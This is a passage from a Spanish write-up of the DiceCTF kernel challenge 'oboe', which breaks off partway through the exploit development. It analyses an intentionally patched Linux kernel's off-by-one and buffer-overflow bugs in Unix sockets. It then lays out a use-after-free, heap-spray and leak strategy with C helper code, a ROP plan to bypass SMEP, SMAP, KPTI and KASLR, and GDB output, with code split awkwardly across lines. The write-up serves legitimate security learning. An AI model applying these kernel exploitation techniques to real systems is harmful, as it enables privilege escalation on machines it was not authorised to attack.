<!-- 来源：https://7rocky.github.io/ctf/other/dicectf/oboe/ ｜ 抓取：2026-10-14 14:32 ｜ 发布：unknown -->
# oboe

> 赛事：7rocky/dicectf ｜ 方向：misc ｜ 原文：https://7rocky.github.io/ctf/other/dicectf/oboe/
> 发布日期：**未能从页面识别（unknown）** ｜ 抓取日期：2026-10-14
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

Linux Exploitation Expert — HackTricks Training

Progresa desde los fundamentos de explotación de binarios hasta el desarrollo avanzado de exploits para Linux en espacio de usuario, heap , ARM, kernel y navegadores.

Se nos proporciona el kernel de Linux (versión 6.13.8) con algunos parches aplicados en el siguiente Dockerfile :

```
FROM
 
ubuntu
:
24.04
 
AS
 
build

ARG
 
KVER
=
6.13.8

ENV
 
DEBIAN_FRONTEND
=
noninteractive

RUN
 
apt-get
 
update
 
&&
 
apt-get
 
install
 
-yq
 
--no-install-recommends
 
\

 
bc
 
bison
 
build-essential
 
cpio
 
flex
 
libelf-dev
 
libssl-dev
 
python3
 
\

 
&&
 
rm
 
-rf
 
/var/lib/apt/lists/*

WORKDIR
 
/build

ADD
 
https://cdn.kernel.org/pub/linux/kernel/v6.x/linux
-
${KVER}
.tar.xz
 
/build/

RUN
 
tar
 
-xf
 
linux-
${KVER}
.tar.xz
 
&&
 
mv
 
linux-
${KVER}
 
linux

WORKDIR
 
/build/linux

COPY
 
kconfig
 
.config

COPY
 
af_unix.c.patch
 
.

RUN
 
sed
 
-i
 
'0,/BUG/s/BUG/
\/\/
BUG/'
 
net/socket.c

RUN
 
sed
 
-i
 
'0,/gets/{/gets/s/^/__attribute__((no_stack_protec
tor))
 
/}'
 
net/socket.c

RUN
 
patch
 
-p1
 
<
 
af_unix.c.patch

RUN
 
make
 
-j
$
(nproc)

FROM
 
scratch
 
AS
 
export

COPY
 
--from
=
build
 
/build/linux/arch/x86/boot/bzImage
 
/
```

También nos dan los siguientes archivos, que son habituales en retos de explotación de kernel:

```
$
 
ls

Dockerfile af_unix.c.patch 
initramfs.cpio.gz
 linux.dockerfile
Makefile bzImage kconfig 
run
```

Intentaré hacer un writeup detallado sobre este reto, mostrando el entorno de trabajo, el análisis del código fuente, la estrategia de explotación y el desarrollo del exploit . Tengo que admitir que sé lo básico de explotación de kernel, por lo que puede haber algunos conceptos que no sean precisos, lo haré lo mejor que pueda.

## Configuración del entorno

Podemos empezar por descargar el código fuente del kernel y aplicar los parches siguiendo los pasos del Dockerfile . Para fines de depuración, podemos agregar algunas propiedades al archivo .config : CONFIG_DEBUG_INFO=y para mantener los símbolos en la imagen vmlinux y CONFIG_DEBUG_DWARF4=y para habilitar el soporte de código fuente en GDB, que podría ser útil. Luego, llamamos a make y esperamos un tiempo a que compile. El resultado es un archivo vmlinux y una imagen comprimida, denominada normalmente bzImage o vmlinuz .

Por otro lado, tenemos initramfs.cpio.gz , que es el sistema de archivos base. Podemos descomprimirlo usando gzip y cpio . En muchos retos de kernel, necesitamos descomprimir el sistema de archivos para encontrar un device vulnerable. Esta vez, el sistema de archivos no contiene nada importante:

```
$
 
mkdir
 initramfs

$
 
gzip
 -kd 
initramfs.cpio.gz

$
 
cd
 
initramfs

$
 
cpio
 -i < 
../initramfs.cpio

2359 blocks

$
 
rm
 
../initramfs.cpio

$
 
ls

bin
 flag 
init
 
sbin usr
```

En los retos de kernel, escribiremos el exploit en C, y el binario compilado deberá estar dentro del sistema de archivos antes de que comience la emulación. Por esta razón, debemos compilar el exploit , copiar el binario en el sistema de archivos, comprimir el sistema de archivos y finalmente emular el kernel. En general, los parámetros de emulación y el comando qemu están en un script llamado run o similar:

```
qemu-system-x86_64
 
\

 
-kernel
 
bzImage
 
\

 
-initrd
 
initramfs.cpio.gz
 
\

 
-monitor
 
none
 
\

 
-append
 
"console=ttyS0 quiet oops=panic"
 
\

 
-cpu
 
qemu64,+smep,+smap
 
\

 
-m
 
128M
 
\

 
-nographic
 
\

 
-no-reboot
```

El desarrollo de los exploits de kernel lleva más tiempo porque el proceso anterior toma cierto tiempo. Normalmente uso un script como el siguiente para hacer todo a la vez:

```
#!/usr/bin/env bash

musl-gcc
 
-static
 
-o
 
solve
 
solve.c
 
||
 
exit
 
1

mv
 
solve
 
initramfs

cd
 
initramfs

find
 
.
 
-print0
 
\

|
 
cpio
 
--null
 
-ov
 
--format=newc
 
2>
/dev/null
 
\

|
 
gzip
 
-9
 
>
 
../initramfs.cpio.gz

cd
 
..

qemu-system-x86_64
 
\

 
-kernel
 
bzImage
 
\

 
-initrd
 
initramfs.cpio.gz
 
\

 
-monitor
 
none
 
\

 
-append
 
"console=ttyS0 quiet oops=panic nokaslr"
 
\

 
-cpu
 
qemu64,+smep,+smap
 
\

 
-m
 
128M
 
\

 
-nographic
 
\

 
-no-reboot
 
\

 
-s
```

Obsérvese que añadí una opción -s en el comando de qemu , que permite la depuración remota en el puerto 1234. Además, agregué nokaslr en la opción -append , para facilitar la depuración, aunque escribiremos el exploit como si KASLR estuviera habilitado.

Por último, pero no menos importante, debemos modificar el script init dentro del sistema de archivos para iniciar sesión directamente como root dentro del kernel. Esto es necesario para leer /proc/kallsyms :

```
- setsid /bin/cttyhack setuidgid 1000 /bin/sh

+ setsid /bin/cttyhack setuidgid 0 /bin/sh
```

Para usar el bzImage recién compilado, podemos hacer una copia de seguridad del proporcionado en el reto y usar un enlace simbólico:

```
$
 
mv
 
bzImage
 bzImage_orig

$
 
ln
 -s 
linux-6.13.8/arch/x86/boot/bzImage
 bzImage
```

En este punto, podemos escribir un programa simple en un archivo solve.c y usar el script para ejecutarlo en el kernel, como sanity check .

## Análisis del código fuente

En esta sección, identificaremos vulnerabilidades presentes en el código fuente parcheado y las estructuras y funciones involucradas. Recomiendo usar un buen editor de código para poder buscar en varios archivos, saltar a la definición, encontrar llamadas de funciones, etc.

### Parches

Revisemos los parches que se han aplicado al código fuente del kernel.

El parche más notable está en af_unix.patch :

```
RUN
 
patch
 
-p1
 
<
 
af_unix.c.patch
```

```
--- a/net/unix/af_unix.c

+++ b/net/unix/af_unix.c

@@ -325,7 +325,7 @@

 

 refcount_set(&addr->refcnt, 1);

 addr->len = addr_len;

- memcpy(addr->name, sunaddr, addr_len);

+ memcpy(addr->name, sunaddr, addr_len + 1);

 

 return addr;

 }
```

Esta es la función completa:

```
static
 
struct
 
unix_address
 
*
unix_create_addr
(
struct
 
sockaddr_un
 
*
sunaddr
,

 
int
 
addr_len
)

{

 
struct
 
unix_address
 
*
addr
;

 
addr
 
=
 
kmalloc
(
sizeof
(
*
addr
) 
+
 
addr_len
, 
GFP_KERNEL
);

 
if
 (
!
addr
)

 
return
 
NULL
;

 
refcount_set
(
&
addr
->
refcnt
, 
1
);

 
addr
->
len
 
=
 
addr_len
;

 
memcpy
(
addr
->
name
, 
sunaddr
, 
addr_len
 
+
 
1
);

 
return
 
addr
;

}
```

La función anterior tiene un overflow por un byte, también conocido como off-by-one , en una estructura del heap llamada unix_address .

Este elimina el canario de la pila:

```
RUN
 
sed
 
-i
 
'0,/gets/{/gets/s/^/__attribute__((no_stack_protec
tor))
 
/}'
 
net/socket.c
```

La función afectada es getsockname :

```
/*

 * Get the local address ('name') of a socket obje
ct. Move the obtained

 * name to user space.

 */

__attribute__
((no_stack_protector)) 
int
 
__sys_getsockname
(
int
 
fd
, 
struct
 
sockaddr
 
__user
 
*
usockaddr
,

 
int
 
__user
 
*
usockaddr_len
)

{

 
struct
 
socket
 
*
sock
;

 
struct
 
sockaddr_storage
 
address
;

 
CLASS
(
fd
, 
f
)(
fd
);

 
int
 
err
;

 
if
 (
fd_empty
(
f
))

 
return
 
-
EBADF
;

 
sock
 
=
 
sock_from_file
(
fd_file
(
f
));

 
if
 (
unlikely
(
!
sock
))

 
return
 
-
ENOTSOCK
;

 
err
 
=
 
security_socket_getsockname
(
sock
);

 
if
 (
err
)

 
return
 
err
;

 
err
 
=
 
READ_ONCE
(
sock
->
ops
)->
getname
(
sock
, (
struct
 
sockaddr
 
*
)
&
address
, 
0
);

 
if
 (
err
 
<
 
0
)

 
return
 
err
;

 /* "err" is actually length in this case */

 
return
 
move_addr_to_user
(
&
address
, 
err
, 
usockaddr
, 
usockaddr_len
);

}

SYSCALL_DEFINE3
(
getsockname
, 
int
, 
fd
, 
struct
 sockaddr __user 
*
, usockaddr,

 
int
 __user 
*
, usockaddr_len)

{

 
return
 
__sys_getso
ckname
(
fd
, usockaddr, usockaddr_len);

}
```

¿Por qué eliminarían el canario de la pila? Bueno, la respuesta viene con el próximo parche.

Este comenta una línea de código específica:

```
RUN
 
sed
 
-i
 
'0,/BUG/s/BUG/
\/\/
BUG/'
 
net/socket.c
```

La función afectada es move_addr_to_user , que se llama en __sys_getsockname :

```
/**

 * 
move_addr_to_user
 - copy an address to user space

 * 
@kaddr:
 kernel space address

 * 
@klen:
 length of address in kernel

 * 
@uaddr:
 user space address

 * 
@ulen:
 pointer to user length field

 *

 * The value pointed to by ulen on entry is the bu
ffer length available.

 * This is overwritten with the buffer space used.
 -EINVAL is returned

 * if an overlong buffer is specified or a negativ
e buffer size. -EFAULT

 * is returned if either the buffer or the length 
field are not

 * accessible.

 * After copying the data up to the limit the user
 specifies, the true

 * length of the data is written over the length l
imit the user

 * specified. Zero is returned for a success.

 */

static
 
int
 
move_addr_to_user
(
struct
 
sockaddr_storage
 
*
kaddr
, 
int
 
klen
,

 
void
 
__user
 
*
uaddr
, 
int
 
__user
 
*
ulen
)

{

 
int
 
err
;

 
int
 
len
;

 
//BUG_ON(klen > sizeof(struct sockaddr_storage));

 
err
 
=
 
get_user
(
len
, 
ulen
);

 
if
 (
err
)

 
return
 
err
;

 
if
 (
len
 
>
 
klen
)

 
len
 
=
 
klen
;

 
if
 (
len
 
<
 
0
)

 
return
 
-
EINVAL
;

 
if
 (
len
) {

 
if
 (
audit_sockaddr
(
klen
, 
kaddr
))

 
return
 
-
ENOMEM
;

 
if
 (
copy_to_user
(
uaddr
, 
kaddr
, 
len
))

 
return
 
-
EFAULT
;

 }

 /*

 * "fromlen shall refer to the value before 
truncation.."

 * 1003.1g

 */

 
return
 
__put_user
(
klen
, 
ulen
);

}
```

Estos dos parches introducen una vulnerabilidad de Buffer Overflow en caso de que podamos controlar el valor de klen y hacerlo más grande que sizeof(struct sockaddr_storage) , ya que han quitado la comprobación.

Por un lado, podemos fugar información más allá de la estructura sockaddr_storage porque move_addr_to_user copiará la cantidad de bytes que especifiquemos en un buffer controlado por el usuario. Por otro lado, READ_ONCE(sock->ops)->getname llamará a unix_getname porque estaremos tratando con sockets de dominio Unix (UDS), y hay una instrucción memcpy en una variable del stack (que viene de __sys_getsockname ) usando el valor de addr->len que podríamos controlar:

```
static
 
int
 
unix_getname
(
struct
 
socket
 
*
sock
, 
struct
 
sockaddr
 
*
uaddr
, 
int
 
peer
)

{

 
struct
 
sock
 
*
sk
 
=
 
sock
->
sk
;

 
struct
 
unix_address
 
*
addr
;

 
DECLARE_SOCKADDR
(
struct
 sockaddr_un 
*
, 
sunaddr
, 
uaddr
);

 
int
 
err
 
=
 
0
;

 
// ...

 
addr
 
=
 
smp_load_acquire
(
&
unix_sk
(
sk
)->
addr
);

 
if
 (
!
addr
) {

 
// ...

 } 
else
 {

 
err
 
=
 
addr
->
len
;

 
memcpy
(
sunaddr
, 
addr
->
name
, 
addr
->
len
);

 
// ...

 }

 
sock_put
(
sk
);

out:

 
return
 
err
;

}
```

Por lo tanto, podremos fugar direcciones de memoria y sobrescribir la dirección de retorno, sin tener que preocuparnos por el canario porque __sys_getsockname tiene esta mitigación deshabilitada.

Entonces, en resumen:

Off-by-one en un objeto del heap correspondiente a una estructura unix_address

Buffer overflow de lectura en __sys_getsockname y move_addr_to_user mientras que controlemos klen

Buffer overflow de escritura en __sys_getsockname y unix_getname mientras que controlemos klen

### Estructuras

Ahora, analicemos las estructuras que podrían estar involucradas en el exploit . En primer lugar unix_address :

```
struct
 
unix_address
 {

 
refcount_t
 
refcnt
;

 
int
 
len
;

 
struct
 
sockaddr_un
 
name
[]
;

};
```

Como se puede ver, esta estructura tiene un tamaño mínimo de 8 bytes ya que refcount_t es básicamente un int (4 bytes) y tenemos otro int para len . Obsérvese que la estructura puede tener un tamaño variable porque name es un array vacío. Esa es la razón por la que esta estructura debe inicializarse dinámicamente con kmalloc . El siguiente fragmento proviene de unix_create_addr , donde podemos controlar el valor de addr_len :

```
struct
 
unix_address
 
*
addr
;

 
addr
 
=
 
kmalloc
(
sizeof
(
*
addr
) 
+
 
addr_len
, 
GFP_KERNEL
);
```

El atributo refcnt es interesante, porque determina si la estructura se puede liberar o no con unix_release_addr :

```
static
 
inline
 
void
 
unix_release_addr
(
struct
 
unix_address
 
*
addr
)

{

 
if
 (
refcount_dec_and_test
(
&
addr
->
refcnt
))

 
kfree
(
addr
);

}
```

La función refcount_dec_and_test decrementa el valor de refcnt en 1 y devuelve true si el nuevo valor es 0 . Si esto sucede, el objeto unix_address se libera usando kfree .

Por lo tanto, si logramos modificar el valor de refcnt de uno de estos objetos, podríamos causar situación de Use After Free (UAF). Obsérvese que esto se puede lograr si explotamos el off-by-one en dos objectos unix_address adyacentes.

Esta es sockaddr_un , que aparece en la estructura unix_address :

```
#define
 
UNIX_PATH_MAX
 
108

struct
 
sockaddr_un
 {

 
__kernel_sa_family_t
 
sun_family
;
 /* AF_UNIX */

 
char
 
sun_path
[
UNIX_PATH_MAX
];
 /* pathname */

};
```

Se trata de una estructura de 110 bytes porque __kernel_sa_family_t es un alias para unsigned short . Esta estructura es relevante porque estará involucrada en la explotación del off-by-one ( sunaddr ):

```
addr
->
len
 
=
 
addr_len
;

 
memcpy
(
addr
->
name
, 
sunaddr
, 
addr_len
 
+
 
1
);
```

### Funciones

Ahora, veamos cómo podemos llamar a cada una de las funciones anteriores. Como estaremos trabajando con sockets de dominio Unix, es bueno tener un poco de conocimiento sobre cómo funcionan. Dejaré dos recursos que me ayudaron a comprender el funcionamiento interno de estos:

Unix socket programming in C

Getting Started With Unix Domain Sockets

En resumen, los UDS se utilizan para la comunicación entre procesos (IPC). El proceso es el siguiente:

El servidor crea un socket (descriptor de archivo)

El servidor se enlaza ( bind ) a un nombre dado

El servidor se pone a la escucha de conexiones (no bloqueante)

Un cliente intenta conectarse

El servidor acepta la conexión entrante (bloqueante)

Una vez que llega una conexión, se utiliza un nuevo descriptor de archivo para leer y escribir

Cada uno de estos pasos se gestiona con instrucciones syscall . Tenemos funciones auxiliares para cada uno de los procedimientos, con un nombre autoexplicativo: socket , bind , listen , connect , accept . Cada uno de los manejadores de syscall se encuentra definido en net/socket.c bajo el nombre __sys_<nombre> . Por ejemplo, este es __sys_bind :

```
int
 
__sys_bind
(
int
 
fd
, 
struct
 
sockaddr
 
__user
 
*
umyaddr
, 
int
 
addrlen
)

{

 
struct
 
socket
 
*
sock
;

 
struct
 
sockaddr_storage
 
address
;

 
CLASS
(
fd
, 
f
)(
fd
);

 
int
 
err
;

 
if
 (
fd_empty
(
f
))

 
return
 
-
EBADF
;

 
sock
 
=
 
sock_from_file
(
fd_file
(
f
));

 
if
 (
unlikely
(
!
sock
))

 
return
 
-
ENOTSOCK
;

 
err
 
=
 
move_addr_to_kernel
(
umyaddr
, 
addrlen
, 
&
address
);

 
if
 (
unlikely
(
err
))

 
return
 
err
;

 
return
 
__sys_bind_socket
(
sock
, 
&
address
, 
addrlen
);

}

SYSCALL_DEFINE3
(
bind
, 
int
, fd, 
struct
 sockaddr 
__user
 
*
, umyaddr, 
int
, addrlen)

{

 
return
 
__sys_bind
(
fd
, 
umyaddr
, 
addrlen
);

}
```

Esta función es relevante porque hay una variable de tipo sockaddr_storage en el stack ( address ), donde se copian nuestros datos de usuario. Luego, la referencia a este objeto se envía a __sys_bind_socket :

```
int
 
__sys_bind_socket
(
struct
 
socket
 
*
sock
, 
struct
 
sockaddr_storage
 
*
address
,

 
int
 
addrlen
)

{

 
int
 
err
;

 
err
 
=
 
security_socket_bind
(
sock
, (
struct
 
sockaddr
 
*
)
address
,

 
addrlen
);

 
if
 (
!
err
)

 
err
 
=
 
READ_ONCE
(
sock
->ops)->
bind
(
sock
,

 (
struct
 
sockaddr
 
*
)
address
,

 
addrlen
);

 
return
 
err
;

}
```

Esta función llama a la función específica de bind de la implementación del socket . En el caso de UDS, es unix_bind :

```
static
 
int
 
unix_bind
(
struct
 
socket
 
*
sock
, 
struct
 
sockaddr
 
*
uaddr
, 
int
 
addr_len
)

{

 
struct
 
sockaddr_un
 
*
sunaddr
 
=
 (
struct
 
sockaddr_un
 
*
)
uaddr
;

 
struct
 
sock
 
*
sk
 
=
 
sock
->
sk
;

 
int
 
err
;

 
if
 (
addr_len
 
==
 
offsetof
(
struct
 sockaddr_un, sun_path) 
&&

 
sunaddr
->
sun_family
 
==
 
AF_UNIX
)

 
return
 
unix_autobind
(
sk
);

 
err
 
=
 
unix_validate_addr
(
sunaddr
, 
addr_len
);

 
if
 (
err
)

 
return
 
err
;

 
if
 (
sunaddr
->
sun_path
[
0
])

 
err
 
=
 
unix_bind_bsd
(
sk
, 
sunaddr
, 
addr_len
);

 
else

 
err
 
=
 
unix_bind_abstract
(
sk
, 
sunaddr
, 
addr_len
);

 
return
 
err
;

}
```

Obsérvese que sunaddr (retipada de uaddr ) todavía referencia a la variable address del stack de __sys_bind .

En el caso de que addr_len sea 2 , entonces se llamará a unix_autobind , que implica que el usuario no especificó ningún nombre para el UDS. En realidad, no necesitamos esta rama de ejecución, por lo que tendremos que poner valores de nombre y longitud, de manera que se llame a unix_validate_addr :

```
/*

 * Check unix socket name:

 * - should be not zero length.

 * - if started by not zero, should be NUL
L terminated (FS object)

 * - if started by zero, it is 
abstract
 name.

 */

static
 
int
 
unix_validate_addr
(
struct
 
sockaddr_un
 
*
sunaddr
, 
int
 
addr_len
)

{

 
if
 (
addr_len
 
<=
 
offsetof
(
struct
 sockaddr_un, sun_path) 
||

 
addr_len
 
>
 
sizeof
(
*
sunaddr
))

 
return
 
-
EINVAL
;

 
if
 (
sunaddr
->
sun_family
 
!=
 
AF_UNIX
)

 
return
 
-
EINVAL
;

 
return
 
0
;

}
```

Esta función confirma que estamos usando UDS ( AF_UNIX ) y que el valor addr_len dado no excede del tamaño de una estructura sockaddr_un (110 bytes).

Después de eso, si el primer byte de sunaddr->sun_path no es un byte nulo, se llamará a la función unix_bind_bsd :

```
static
 
int
 
unix_bind_bsd
(
struct
 
sock
 
*
sk
, 
struct
 
sockaddr_un
 
*
sunaddr
,

 
int
 
addr_len
)

{

 
umode_t
 
mode
 
=
 
S_IFSOCK
 
|

 (
SOCK_INODE
(
sk
->
sk_socket
)->
i_mode
 
&
 
~
current_umask
());

 
struct
 
unix_sock
 
*
u
 
=
 
unix_sk
(
sk
);

 
unsigned
 
int
 
new_hash
, 
old_hash
;

 
struct
 
net
 
*
net
 
=
 
sock_net
(
sk
);

 
struct
 
mnt_idmap
 
*
idmap
;

 
struct
 
unix_address
 
*
addr
;

 
struct
 
dentry
 
*
dentry
;

 
struct
 
path
 
parent
;

 
int
 
err
;

 
addr_len
 
=
 
unix_mkname_bsd
(
sunaddr
, 
addr_len
);

 
addr
 
=
 
unix_create_addr
(
sunaddr
, 
addr_len
);

 
if
 (
!
addr
)

 
return
 
-
ENOMEM
;

 
// ...

}
```

Nótese que addr_len se actualiza en unix_mkname_bsd antes de llamar a unix_create_addr (recordemos que esta función está parcheada para tener una vulnerabilidad de off-by-one ). La actualización se basa en strlen , por lo que puede ser más difícil trabajar con esta función por este motivo.

Por otro lado, si sunaddr->sun_path empieza por un byte nulo, se llamará a unix_bind_abstract :

```
static
 
int
 
unix_bind_abstract
(
struct
 
sock
 
*
sk
, 
struct
 
sockaddr_un
 
*
sunaddr
,

 
int
 
addr_len
)

{

 
struct
 
unix_sock
 
*
u
 
=
 
unix_sk
(
sk
);

 
unsigned
 
int
 
new_hash
, 
old_hash
;

 
struct
 
net
 
*
net
 
=
 
sock_net
(
sk
);

 
struct
 
unix_address
 
*
addr
;

 
int
 
err
;

 
addr
 
=
 
unix_create_addr
(
sunaddr
, 
addr_len
);

 
if
 (
!
addr
)

 
return
 
-
ENOMEM
;

 
// ...

}
```

Y esta función simplemente llama a unix_create_addr sobre el valor de addr_len , por lo que es más conveniente para la explotación.

El resto de las funciones involucradas en UDS no son tan relevantes para mostrarlas aquí. El único punto a mencionar es que unix_stream_connect (llamada desde __sys_connect ) incrementa el valor de refcnt del correspondiente objeto unix_address . Tal vez otro hecho útil es que cada llamada a socket asigna un objeto de 256 bytes ( struct file ) en el heap del kernel.

## Estrategia de explotación

El bug principal que tenemos es un off-by-one en el heap del kernel, específicamente en los objetos unix_address . Los otros dos parches están destinados a hacer la ruta de explotación más clara. Vamos a revisarlo de nuevo:

```
struct
 
unix_address
 {

 
refcount_t
 
refcnt
;

 
int
 
len
;

 
struct
 
sockaddr_un
 
name
[]
;

};
```

```
static
 
struct
 
unix_address
 
*
unix_create_addr
(
struct
 
sockaddr_un
 
*
sunaddr
,

 
int
 
addr_len
)

{

 
struct
 
unix_address
 
*
addr
;

 
addr
 
=
 
kmalloc
(
sizeof
(
*
addr
) 
+
 
addr_len
, 
GFP_KERNEL
);

 
if
 (
!
addr
)

 
return
 
NULL
;

 
refcount_set
(
&
addr
->
refcnt
, 
1
);

 
addr
->
len
 
=
 
addr_len
;

 
memcpy
(
addr
->
name
, 
sunaddr
, 
addr_len
 
+
 
1
);

 
return
 
addr
;

}
```

Si obtenemos dos objetos unix_address contiguos y usamos el superior para desbordar en el inferior, podríamos modificar el valor de refcnt :

### Use After Free

La idea de esto es obtener una situación de UAF. Podemos lograr esto de la siguiente manera:

Enlazamos dos sockets , como en el diseño anterior

Escuchamos y aceptamos una conexión de un socket cliente al enlace inferior, de modo que el refcnt sube a 2 y obtenemos dos referencias al mismo objeto unix_address (una para el servidor y otra para el cliente)

Liberamos el objeto unix_address de arriba y lo asignamos otra vez para explotar la vulnerabilidad off-by-one . En concreto, necesitamos desbordar con un byte \x01

Ahora que el valor de refcnt ha sido modificado artificialmente a 1 , podemos cerrar el descriptor de archivo del socket cliente asociado al objeto unix_address inferior, de manera que refcnt baja a 0 y el objeto se libera

En este punto, el descriptor de archivo del socket servidor todavía mantiene una referencia a este objeto unix_address inferior, aunque ha sido liberado

Como resultado, podemos llamar a getsockname en el socket UAF para fugar las direcciones de memoria del objeto liberado (principalmente direcciones del heap del kernel).

Incluso, podemos modificar artificialmente el valor de len en el socket UAF para que podamos usarlo como un Buffer Overflow para leer y escribir fuera de límites ( out-of-bounds ).

Además, podríamos intentar asignar otro objeto del kernel que se ajuste a esta región de memoria y leer de ella usando getsockname nuevamente. Sin embargo, esto no funcionará porque si len tiene un valor muy grande (por ejemplo, una dirección del kernel), la función unix_getname fallará debido a memcpy(sunaddr, addr->name, addr->len) , que es precisamente la instrucción que permite leer fuera de los límites si controlamos addr->len , pero con un valor más reducido.

Entonces, el camino de explotación en alto nivel es:

Obtener una situación de UAF en un objeto unix_address

Leer con getsockname para fugar direcciones del heap del kernel

Modificar el valor de len para habilitar la lectura y la escritura fuera de los límites

Fugar direcciones del kernel desde una estructura debajo del objeto UAF

Modificar la dirección de retorno de __sys_getsockname para colocar una cadena ROP y conseguir ejecución de código arbitrario (ACE)

### Mitigaciones

Para el último paso, debemos tener en cuenta que SMEP, SMAP y KPTI están habilitados (así como KASLR). Se pueden encontrar explicaciones detalladas de estas protecciones del kernel en Learning Linux Kernel Exploitation - Part 2 (de hecho, también se recomienda leer Learning Linux Kernel Exploitation - Part 1 y Learning Linux Kernel Exploitation - Part 3 si se quiere aprender aún más sobre explotación de kernel).

En resumen, SMEP bloquea la ejecución de código en las páginas de user-land , pero se puede evitar con ROP; SMAP bloquea el acceso a las páginas de user-land , por lo que la única forma de evitarlo es mantener la cadena ROP en kernel-land ; y KPTI significa que el kernel mantiene dos conjuntos de páginas, uno para kernel-land y otro para user-land , pero se puede evitar fácilmente utilizando lo que se conoce como trampolín KPTI, que es la manera que tiene el kernel de volver a user-land de manera segura.

## Desarrollo del exploit

Dado que utilizaremos funciones relacionadas con UDS varias veces, vale la pena escribir algunas funciones auxiliares para este propósito:

```
void
 
do_bind
(
int
 
sockfd
, 
char
*
 
sun_path
, 
int
 
addr_len
) {

 
struct
 sockaddr_un addr 
=
 { .sun_family 
=
 AF_UNIX, .sun_path 
=
 { 
0
 } };

 
memcpy
(addr.sun_path 
+
 
1
, sun_path, 
4
);

 
if
 (
bind
(sockfd, (
struct
 sockaddr
*
) 
&
addr, addr_len) 
<
 
0
) {

 
perror
(
"bind"
);

 
exit
(errno);

 }

}

void
 
do_connect
(
int
 
sockfd
, 
char
*
 
sun_path
, 
int
 
addr_len
) {

 
struct
 sockaddr_un addr 
=
 { .sun_family 
=
 AF_UNIX, .sun_path 
=
 { 
0
 } };

 
memcpy
(addr.sun_path 
+
 
1
, sun_path, 
4
);

 
if
 (
connect
(sockfd, (
struct
 sockaddr
*
) 
&
addr, addr_len) 
<
 
0
) {

 
perror
(
"connect"
);

 
exit
(errno);

 }

}

int
 
do_accept
(
int
 
sockfd
) {

 
int
 fd 
=
 
accept
(sockfd, 
NULL
, 
NULL
);

 
if
 (fd 
<
 
0
) {

 
perror
(
"accept"
);

 
exit
(errno);

 }

 
return
 fd;

}

void
 
do_listen
(
int
 
sockfd
) {

 
if
 (
listen
(sockfd, 
1
) 
<
 
0
) {

 
perror
(
"listen"
);

 
exit
(errno);

 }

}

void
 
do_getsockname
(
int
 
sockfd
, 
struct
 sockaddr_un
*
 
addr
) {

 
socklen_t
 len 
=
 
0x
40
;

 
if
 (
getsockname
(sockfd, (
struct
 sockaddr
*
) addr, 
&
len) 
<
 
0
) {

 
perror
(
"getsockname"
);

 
exit
(errno);

 }

}
```

Obsérvese cómo do_bind deja sunaddr->sun_path[0] = '\0' de manera que el objeto unix_address se crea con unix_bind_abstract .

### Fugando direcciones de memoria

En primer lugar, comenzaremos asignando muchos objetos unix_address :

```
int
 spray[
200
];

 
for
 (
int
 i 
=
 
0
; i 
<
 
200
; i
++
) {

 spray[i] 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
char
 buf[
8
] 
=
 { 
0
 };

 
sprintf
(buf, 
"a
%d
"
, i);

 
do_bind
(spray[i], buf, 
0x
18
 
-
 
1
);

 }
```

Esta es una especie de heap spray , pero el único propósito de esto es consumir slots que estuvieran liberados en el slab antes de ejecutar el exploit , de manera que las asignaciones posteriores de unix_address sean adyacentes. Esto sucede debido a la siguiente configuración del kernel:

```
#

# Slab allocator options

#

CONFIG_SLUB=y

CONFIG_SLAB_MERGE_DEFAULT=y

# CONFIG_SLAB_FREELIST_RANDOM is not set

# CONFIG_SLAB_FREELIST_HARDENED is not set

# CONFIG_SLAB_BUCKETS is not set

# CONFIG_SLUB_STATS is not set

CONFIG_SLUB_CPU_PARTIAL=y

# CONFIG_RANDOM_KMALLOC_CACHES is not set

# end of Slab allocator options
```

El resumen es que estamos lidiando con el asignador SLUB, sin mitigaciones, porque el orden de las free-lists no es aleatorio, no robustecido e incluso tenemos CONFIG_SLAB_MERGE_DEFAULT=y , que significa que las cachés GPF_KERNEL_ACCOUNT y GFP_KERNEL se fusionan.

Como resultado, hay una estructura muy interesante llamada seq_operations que podemos usar para obtener fugas de memoria del kernel:

```
struct
 seq_operations {

 
void
 
*
 (
*
start) (
struct
 seq_file 
*
m, 
loff_t
 
*
pos);

 
void
 (
*
stop) (
struct
 seq_file 
*
m, 
void
 
*
v);

 
void
 
*
 (
*
next) (
struct
 seq_file 
*
m, 
void
 
*
v, 
loff_t
 
*
pos);

 
int
 (
*
show) (
struct
 seq_file 
*
m, 
void
 
*
v);

};
```

Esta estructura se asigna en kmalloc-cg-32 ( GFP_KERNEL_ACCOUNT ), pero la configuración anterior lo asignará en kmalloc-32 . La estructura se puede asignar abriendo /proc/self/stat , y contendrá punteros a funciones del kernel, por lo que es una buena opción obtener fugas de memoria del kernel.

Incluso, es útil para obtener control sobre $rip , según el blog de ptr-yudai (en japonés). De hecho, he usado esta estructura algunas veces, por ejemplo en knote . Pero esta vez no obtendremos control sobre $rip con esta técnica, solo fugaremos direcciones de memoria.

Por lo tanto, estamos interesados en kmalloc-32 , lo que significa que necesitamos usar valores de sunaddr con una longitud de 0x18 (los 8 bytes restantes provienen de refcnt y len ) para que se ajusten dentro del tamaño del slab . Por lo tanto, los siguientes objetos se asignarán uno tras otro:

```
do_bind
(s1, 
"AAAA"
, 
0x
18
 
-
 
1
);

 
do_bind
(s2, 
"BBBB"
, 
0x
18
 
-
 
1
);

 
int
 seq_fd 
=
 
open
(
"/proc/self/stat"
, O_RDONLY);
```

La podemos comprobarlo en GDB (con el fork de gef de bata24 ). Para este propósito, podemos detener la ejecución del exploit con getchar . Sin embargo, podríamos obtener resultados extraños porque si nuestro programa tarda demasiado en asignar en un lugar específico, otros procesos lo harán en su lugar y el exploit fallará. Como resultado, este exploit es muy difícil de depurar paso a paso. Esta es también la razón por la que asignamos los sockets al comienzo en lugar de entre llamadas a bind .

Así es como se ven los objetos unix_address en el heap :

```
gef> 
search-pattern 0x0000001700000001

[+]
 Searching '
\x01\x00\x00\x00\x17\x00\x00\x00
' in whole memory
...

[+]
 In (0xffff888003a00000-0xffff888007e00000 [rw-] (0x4400000 bytes)
 ...
 0xffff8880043f1460: 
01
 
00
 
00
 
00
 
17
 
00
 
00
 
00
 
01
 
00
 
00
 
61
 
31
 
39
 
39
 
00
 | ...........a199. |
 0xffff8880043f1520: 
01
 
00
 
00
 
00
 
17
 
00
 
00
 
00
 
01
 
00
 
00
 
41
 
41
 
41
 
41
 
00
 | ...........AAAA. |
 0xffff8880043f1540: 
01
 
00
 
00
 
